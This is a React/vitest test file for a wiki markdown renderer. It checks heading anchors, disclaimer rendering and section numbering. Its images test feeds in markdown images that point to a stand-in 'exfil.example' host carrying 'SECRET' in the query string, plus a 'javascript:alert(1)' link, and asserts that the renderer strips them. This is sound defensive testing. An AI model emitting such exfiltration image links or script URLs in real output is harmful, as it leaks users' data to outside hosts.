import { DISCLAIMER, parseSections, WIKI_DISCLAIMER, withDisclaimer } from '@legaltl/shared';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { WikiRenderer } from './WikiRenderer';

/** Ids of the rendered H2 elements, in order. */
function renderedH2Ids(markdown: string): string[] {
  const html = renderToStaticMarkup(<WikiRenderer markdown={markdown} />);
  return [...html.matchAll(/<h2 id="([^"]*)"/g)].map((m) => m[1]!);
}

// §7.2: the anchors the matcher returns (parseSections) must equal the ids the renderer assigns.
const BODIES: Record<string, string> = {
  plain: '## Severability\n\nText.\n\n## Governing law\n\nText.',
  duplicates: '## Notice\n\n## Notice\n\n## Notice',
  'h1 equal to h2': '# Severability\n\n## Severability',
  'inline html': '## <abbr>NDA</abbr> basics\n\n## NDA basics',
  'html then same text': '## Term <span>one</span>\n\n## Term one',
  'inline code and emphasis': '## The `force majeure` *clause*\n\n## **Bold** _words_',
  links: '## See [section 5](#x) and <https://example.com>',
  accents: '## Résumé clause\n\n## Ünïcödé',
  emoji: '## 🙂 Smile clause',
  punctuation: '## What\'s "in" (and out)?',
  'leading digits': '## 1. Introduction\n\n## 2.1 Scope',
  'image in heading': '## ![logo](x.png) Branding',
  setext: 'Setext heading\n---\n\n## Setext heading',
  'user-content prefix': '## user-content-x',
  'heading equal to disclaimer': `## ${WIKI_DISCLAIMER}`,
  'raw html block': '<h2>Raw</h2>\n\n## Raw',
};

describe('WikiRenderer heading ids match parseSections anchors', () => {
  it.each(Object.entries(BODIES))('%s', (_name, body) => {
    const markdown = withDisclaimer(WIKI_DISCLAIMER, body);
    expect(renderedH2Ids(markdown)).toEqual(parseSections(body).map((s) => s.anchor));
  });
});

describe('WikiRenderer', () => {
  it('shows the disclaimer as a notice, separate from the content', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer markdown={withDisclaimer(DISCLAIMER, 'Body **text**.')} />,
    );
    expect(html).toMatch(new RegExp(`<p role="note"[^>]*>${escape(DISCLAIMER)}</p>`));
    expect(html).toContain('<strong>text</strong>');
  });
});

function escape(text: string): string {
  return text.replace(/[[\]]/g, '\\$&');
}

describe('WikiRenderer images', () => {
  it('loads images only from this site (no third-party requests from model output)', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer
        markdown={[
          '![a](https://exfil.example/a.gif?d=SECRET)',
          '![b](//exfil.example/b.gif)',
          '![c](http:exfil.example/c.gif)',
          '![d](/static/d.png)',
          '![e](e.png)',
          '<img src="https://exfil.example/raw.gif">',
        ].join(' ')}
      />,
    );
    expect(html).not.toContain('exfil.example');
    expect(html).toContain('src="/static/d.png"');
    expect(html).toContain('src="e.png"');
    // Blocked images leave no empty src (React warns about it) and show their description.
    expect(html).not.toContain('src=""');
    expect(html).toContain('[image: a]');
    expect(html.match(/<img/g)).toHaveLength(2);
  });

  it('still drops unsafe link protocols', () => {
    const html = renderToStaticMarkup(<WikiRenderer markdown="[x](javascript:alert(1))" />);
    expect(html).not.toContain('javascript:');
  });
});

describe('numbered sections (§13.3)', () => {
  it('numbers H2s by styling only: heading text and anchors are unchanged', () => {
    const markdown = '## Severability\n\nText.\n\n## Governing law\n\nText.';
    const html = renderToStaticMarkup(<WikiRenderer markdown={markdown} />);
    expect(html).toContain('<h2 id="severability">Severability</h2>');
    expect(html).toContain('<h2 id="governing-law">Governing law</h2>');
    expect(html).not.toMatch(/\(\d\)/);
    expect(renderedH2Ids(markdown)).toEqual(parseSections(markdown).map((s) => s.anchor));
  });
});
